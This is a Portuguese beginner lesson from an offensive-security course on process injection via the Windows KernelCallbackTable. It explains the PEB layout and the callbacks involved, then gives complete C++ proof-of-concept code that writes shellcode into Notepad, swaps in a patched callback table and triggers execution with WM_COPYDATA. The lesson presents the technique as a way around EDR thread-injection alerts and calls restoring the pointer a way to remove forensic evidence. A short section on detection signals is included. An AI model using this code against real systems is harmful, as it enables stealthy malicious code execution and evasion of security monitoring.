# 📘 5.10 — Injeção via KernelCallbackTable — Nível Iniciante

> **Objetivo:** Entender o que é a `KernelCallbackTable`, como o Windows usa essa tabela para entregar mensagens, e como a técnica de injeção via KCT sobrescreve uma entrada para executar shellcode **sem criar uma nova thread**. Escrito para quem nunca ouviu falar de PEB, de `user32.dll` ou de `WM_COPYDATA`.

---

## 🧩 1. O Conceito (com suas palavras)

A **`KernelCallbackTable`** é uma **tabela de ponteiros de função** armazenada dentro do **PEB** (Process Environment Block) de cada processo **GUI** (com interface gráfica). Ela é inicializada quando a `user32.dll` é carregada e contém **callbacks** que o **kernel** invoca para enviar **mensagens do Windows** ao processo.

A técnica de **injeção via KernelCallbackTable** funciona assim:

1. Você **duplica** a tabela KCT do processo alvo para um buffer local.
2. Você **modifica** uma entrada da cópia local (ex: `__fnCOPYDATA`) para apontar para o **seu shellcode**.
3. Você **escreve** a cópia modificada em um **novo buffer** no processo alvo.
4. Você **atualiza** o ponteiro `PEB.KernelCallbackTable` para apontar para esse novo buffer.
5. Você **envia** uma mensagem (`WM_COPYDATA`) para a janela do alvo.
6. O **kernel** encaminha a mensagem através do **KernelCallbackTable** — que agora aponta para o **seu shellcode**.
7. O shellcode é executado **dentro do loop de mensagens do Windows** — um caminho de código **completamente legítimo**.

**Por que isso importa?**
Porque **nenhuma chamada `CreateRemoteThread` é necessária**. A execução é acionada pelo **loop de mensagens do Windows** — um caminho de código **legítimo**. Muitos EDRs alertam especificamente sobre **injeção de threads**; essa técnica **ignora completamente** essa classe de detecção.

**Analogia:** A injeção clássica é como **contratar um funcionário novo** (todo mundo vê). A injeção via KCT é como **trocar o nome na lista telefônica** de um funcionário que já existe: quando alguém liga, a ligação vai para o **seu número**, não para o original. O **funcionário original** (o loop de mensagens) continua trabalhando normalmente.

---

## 🧠 2. A Lógica: Como a KCT Funciona (Passo a Passo)

### 2.1 A Estrutura da KCT

A `KernelCallbackTable` fica no **PEB**, no offset **`+0x058`**:

```
PEB (Process Environment Block)
  +0x000  InheritedAddressSpace
  +0x002  ReadImageFileExecOptions
  ...
  +0x058  KernelCallbackTable    <-- ponteiro para o array de callbacks
  ...
```

**O campo `KernelCallbackTable` (offset `+0x058`) contém um ponteiro para um array de ponteiros de função.** Este campo **só existe em processos com interface gráfica (GUI)** — processos que têm a `user32.dll` carregada. Processos somente de console **não** o têm inicializado.

### 2.2 Acessando o PEB

**Via ASM (x64):**
```asm
LocatePEB PROC
    mov rax, qword ptr gs:[60h]  ; GS -> TIB; offset 0x60 = PEB ptr
    ret
LocatePEB ENDP
```

O registrador de segmento **`GS`** em x64 aponta para o **TIB** (Thread Information Block). O deslocamento **`0x60`** no TIB é o **ponteiro para o PEB** do processo atual.

**Via API (para processo remoto):**
```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), NULL);
// pbi.PebBaseAddress = endereço do PEB no processo alvo
```

### 2.3 As Entradas de Callback Principais

| Callback | Gatilho de mensagem | Notas |
| :--- | :--- | :--- |
| `__fnCOPYDATA` | `WM_COPYDATA` | Alvo padrão para esta técnica. |
| `__fnDWORD` | Várias mensagens DWORD | Usado por FinFisher. |
| `__fnNCDESTROY` | `WM_NCDESTROY` | Gatilho alternativo. |
| `__fnCOPYGLOBALDATA` | `WM_COPYGLOBALDATA` | Gatilho alternativo. |

**Qualquer entrada cuja mensagem correspondente possa ser enviada para a janela de destino é um vetor de injeção válido.**

### 2.4 As Estruturas Principais do Windows

**`PROCESS_BASIC_INFORMATION`** — retornado por `NtQueryInformationProcess(ProcessBasicInformation)`. Contém `PebBaseAddress` — o endereço virtual do PEB do processo de destino.

**`KERNELCALLBACKTABLE`** (typedef personalizado) — não definido nos cabeçalhos padrão do SDK. Deve ser definido manualmente:
```c
typedef struct _KERNELCALLBACKTABLE {
    ULONG_PTR __fnCOPYDATA;
    ULONG_PTR __fnCOPYGLOBALDATA;
    ULONG_PTR __fnDWORD;
    ULONG_PTR __fnNCDESTROY;
    // ... outras entradas
} KERNELCALLBACKTABLE, *PKERNELCALLBACKTABLE;
```
O número e a ordem das entradas são documentados no WinDbg através de `dt nt!tagKERNELCALLBACKTABLE`.

**`COPYDATASTRUCT`** — parâmetro obrigatório para `WM_COPYDATA`:
| Campo | Tipo | Descrição |
| :--- | :--- | :--- |
| `dwData` | `ULONG_PTR` | Identificador de dados definido pelo aplicativo. |
| `cbData` | `DWORD` | Tamanho de `lpData` em bytes. |
| `lpData` | `PVOID` | Ponteiro para o bloco de dados. |

### 2.5 As Funções Principais da API

- **`FindWindow(lpClassName, lpWindowName)`** — localiza a janela alvo pelo nome da classe ou título. Retorna um `HWND`. A janela deve pertencer a um processo GUI com `user32.dll` carregada.
- **`GetWindowThreadProcessId(hWnd, &pid)`** — recupera o PID do processo que detém a janela alvo.
- **`OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid)`** — abre o processo de destino. `PROCESS_ALL_ACCESS` é usado na PoC; os direitos mínimos necessários são `PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION`.
- **`NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, ...)`** — resolvido em runtime a partir da `ntdll`. Retorna `PROCESS_BASIC_INFORMATION` contendo `PebBaseAddress`.
- **`ReadProcessMemory` (chamado duas vezes)** — lê o PEB do alvo e lê a KCT do destino.
- **`VirtualAllocEx` + `WriteProcessMemory` (para o shellcode)** — aloca memória RWX no alvo e grava o payload do shellcode.
- **`VirtualAllocEx` + `WriteProcessMemory` (para a KCT corrigida)** — **crítico:** alocar um **novo buffer** no destino para a **cópia KCT corrigida**. **Nunca** aplique o patch na tabela original diretamente — isso causa a **falha do processo de destino** quando mensagens legítimas chegam e o kernel acessa a tabela parcialmente corrigida.
- **`WriteProcessMemory` (atualizar o ponteiro do PEB)** — escreve o endereço do novo KCT em `PEB+0x058` no destino.
- **`SendMessage(hWindow, WM_COPYDATA, 0, (LPARAM)&cds)`** — envia a mensagem `WM_COPYDATA` para a janela de destino. O kernel encaminha essa mensagem através do `KernelCallbackTable[__fnCOPYDATA]` — agora apontando para o **shellcode**. A execução ocorre **sincronamente** dentro do processo de destino antes de `SendMessage` retornar.

### 2.6 A Restauração

Após a execução do shellcode, escreva o endereço KCT **original** de volta para `PEB+0x058`:
```c
WriteProcessMemory(hProcess,
    (PBYTE)pbi.PebBaseAddress + offsetof(PEB, KernelCallbackTable),
    &originalKctAddress, sizeof(ULONG_PTR), NULL);
```
Isso **remove as evidências forenses** da memória.

### 2.7 O Padrão Duplicar-Corrigir-Substituir

**Regra fundamental: nunca modifique o KCT original no local.**

A KCT está **ativa** — o kernel pode chamar entradas a qualquer momento em resposta a mensagens da janela. Alterar entradas diretamente **corrompe** a tabela durante o uso e causa a **falha do sistema**.

**Padrão correto:**
1. Leia o KCT atual do alvo para um buffer local.
2. Corrija a cópia local (`localKct.__fnCOPYDATA = shellcodeAddress`).
3. Aloque um **novo buffer** no destino (`VirtualAllocEx`).
4. Escreva a **cópia local corrigida** no novo buffer de destino.
5. Atualize `PEB.KernelCallbackTable` para apontar para o novo buffer.
6. Acione por `SendMessage`.
7. Restaure `PEB.KernelCallbackTable` para o endereço KCT original.

### 2.8 O Requisito do Processo GUI

`KernelCallbackTable` é inicializado **apenas quando `user32.dll` é carregada**. Isso acontece automaticamente para qualquer processo que crie uma janela. Aplicativos de console sem janela **não** têm o `user32.dll` carregado e possuem `KernelCallbackTable = NULL`.

**Alvos válidos:** `notepad.exe`, `explorer.exe`, `calc.exe`, qualquer navegador, qualquer aplicativo com interface gráfica.
**Alvos inválidos:** `svchost.exe` (instâncias sem interface gráfica), aplicativos puramente de console.

**Para injetar em um processo sem interface gráfica:** utilize uma técnica de injeção diferente (injeção APC, sequestro de thread, etc.).

### 2.9 Comparação com a Injeção `CreateRemoteThread`

| Propriedade | Injeção CRT Clássica | Injeção de KCT |
| :--- | :--- | :--- |
| Gatilho de execução | `CreateRemoteThread` | Bomba de mensagens do Windows. |
| Thread criada | Sim, nova thread visível | **Não** — utiliza thread existente. |
| Alerta EDR (gancho `CreateRemoteThread`) | Sim | **Não**. |
| Requer processo GUI | Não | **Sim**. |
| Requer handle de janela | Não | **Sim**. |
| Restauração possível | Difícil | **Sim** — restaurar ponteiro KCT. |
| Complexidade | Baixo | Médio. |

---

## 💻 3. O Código: Injeção via KCT (Linha por Linha)

Aqui está o código do curso, explicado linha por linha.

```cpp
#include <windows.h>
#include <stdio.h>

typedef struct _KERNELCALLBACKTABLE {
    ULONG_PTR __fnCOPYDATA;
    ULONG_PTR __fnCOPYGLOBALDATA;
    ULONG_PTR __fnDWORD;
    ULONG_PTR __fnNCDESTROY;
} KERNELCALLBACKTABLE, *PKERNELCALLBACKTABLE;

int main() {
    // 1. Encontra a janela alvo
    HWND hWindow = FindWindowA("Notepad", NULL);

    // 2. Obtém o PID do processo
    DWORD pid = 0;
    GetWindowThreadProcessId(hWindow, &pid);

    // 3. Abre o processo
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);

    // 4. Obtém o PEB do processo alvo
    PROCESS_BASIC_INFORMATION pbi = {};
    NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), NULL);

    // 5. Lê o ponteiro KernelCallbackTable do PEB
    ULONG_PTR kctAddress = 0;
    ReadProcessMemory(hProcess,
        (PBYTE)pbi.PebBaseAddress + offsetof(PEB, KernelCallbackTable),
        &kctAddress, sizeof(ULONG_PTR), NULL);

    // 6. Lê a KCT do alvo para um buffer local
    KERNELCALLBACKTABLE localKct = {};
    ReadProcessMemory(hProcess, (LPVOID)kctAddress, &localKct, sizeof(localKct), NULL);

    // 7. Aloca memória para o shellcode no alvo
    LPVOID shellcodeAddr = VirtualAllocEx(hProcess, NULL, sizeof(shellcode),
                                           MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(hProcess, shellcodeAddr, shellcode, sizeof(shellcode), NULL);

    // 8. Modifica a cópia local da KCT
    localKct.__fnCOPYDATA = (ULONG_PTR)shellcodeAddr;

    // 9. Aloca um novo buffer para a KCT corrigida
    LPVOID newKctAddr = VirtualAllocEx(hProcess, NULL, sizeof(localKct),
                                        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    WriteProcessMemory(hProcess, newKctAddr, &localKct, sizeof(localKct), NULL);

    // 10. Atualiza o ponteiro PEB.KernelCallbackTable
    WriteProcessMemory(hProcess,
        (PBYTE)pbi.PebBaseAddress + offsetof(PEB, KernelCallbackTable),
        &newKctAddr, sizeof(ULONG_PTR), NULL);

    // 11. Envia a mensagem WM_COPYDATA para acionar o shellcode
    COPYDATASTRUCT cds = {};
    cds.dwData = 0;
    cds.cbData = 0;
    cds.lpData = NULL;
    SendMessage(hWindow, WM_COPYDATA, 0, (LPARAM)&cds);

    // 12. Restaura o ponteiro original da KCT
    WriteProcessMemory(hProcess,
        (PBYTE)pbi.PebBaseAddress + offsetof(PEB, KernelCallbackTable),
        &kctAddress, sizeof(ULONG_PTR), NULL);

    return 0;
}
```

**O que cada linha faz:**
- `FindWindowA("Notepad", NULL)` → encontra a janela do Notepad.
- `GetWindowThreadProcessId(hWindow, &pid)` → obtém o PID do processo.
- `OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid)` → abre o processo alvo.
- `NtQueryInformationProcess(..., ProcessBasicInformation, &pbi, ...)` → obtém o `PebBaseAddress`.
- `ReadProcessMemory(..., PebBaseAddress + offsetof(PEB, KernelCallbackTable), &kctAddress, ...)` → lê o ponteiro da KCT.
- `ReadProcessMemory(..., kctAddress, &localKct, ...)` → lê a KCT para um buffer local.
- `VirtualAllocEx(..., PAGE_EXECUTE_READWRITE)` → aloca memória para o shellcode.
- `WriteProcessMemory(..., shellcodeAddr, shellcode, ...)` → grava o shellcode.
- `localKct.__fnCOPYDATA = (ULONG_PTR)shellcodeAddr` → modifica a cópia local da KCT.
- `VirtualAllocEx(..., PAGE_READWRITE)` → aloca um novo buffer para a KCT corrigida.
- `WriteProcessMemory(..., newKctAddr, &localKct, ...)` → grava a KCT corrigida no novo buffer.
- `WriteProcessMemory(..., PebBaseAddress + offsetof(PEB, KernelCallbackTable), &newKctAddr, ...)` → atualiza o ponteiro do PEB.
- `SendMessage(hWindow, WM_COPYDATA, 0, (LPARAM)&cds)` → envia a mensagem que aciona o shellcode.
- `WriteProcessMemory(..., &kctAddress, ...)` → restaura o ponteiro original da KCT.

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio, linkando `user32.lib`, `ntdll.lib`).
2. **Abra o Notepad** (ou qualquer processo GUI).
3. **Rode** o programa. O shellcode deve executar (ex: a calculadora deve abrir).
4. **Verifique** se **não** houve `CreateRemoteThread` (o que é o ponto da técnica).
5. **Conclusão:** Se o shellcode executou **sem** `CreateRemoteThread`, você **entendeu** a injeção via KCT.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **`FindWindow` retorna `NULL`:** verifique se o título da janela está correto.
- **O processo não tem `KernelCallbackTable`:** o processo alvo pode não ter `user32.dll` carregada (ex: `svchost.exe` sem interface gráfica). Use um processo GUI.
- **O shellcode não executa:** verifique se o `SendMessage` foi chamado com uma mensagem que aciona o callback correto (`WM_COPYDATA` para `__fnCOPYDATA`).
- **O processo alvo crasha:** você modificou a KCT original no local (em vez de criar uma cópia). Sempre use o padrão **Duplicar-Corrigir-Substituir**.
- **O EDR vê:** `VirtualAllocEx` + `WriteProcessMemory` em processo cruzado (os sinais clássicos de injeção ainda estão presentes). A escrita em `PEB+0x058` em outro processo é **altamente específica**; EDRs com monitoramento de integridade do PEB detectam isso imediatamente. A sequência `VirtualAllocEx` + `WriteProcessMemory` + `SendMessage` é um **indicador conhecido** de injeção de KCT. `NtQueryInformationProcess(ProcessBasicInformation)` é o mesmo sinal da falsificação de linha de comando — consulta ao endereço do PEB de outro processo. Após a restauração do ponteiro, o campo `PEB.KernelCallbackTable` fica limpo; analisadores de memória que verificam apenas o ponteiro (e não o buffer de shellcode alocado) podem não detectar. A alocação do shellcode (`VirtualAllocEx`) **permanece** na memória do processo alvo mesmo após a restauração do KCT; a varredura de memória ainda a encontra.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **Outras entradas da KCT:** estude o uso de `__fnDWORD`, `__fnNCDESTROY`, `__fnCOPYGLOBALDATA` como gatilhos alternativos.
- **FinFisher/FinSpy:** estude como o FinFisher usa a KCT (`__fnDWORD`) para injeção.
- **Lazarus APT:** estude a documentação do Lazarus (janeiro de 2022) sobre injeção via KCT.
- **PEB integrity monitoring:** estude como os EDRs detectam a escrita em `PEB+0x058`.
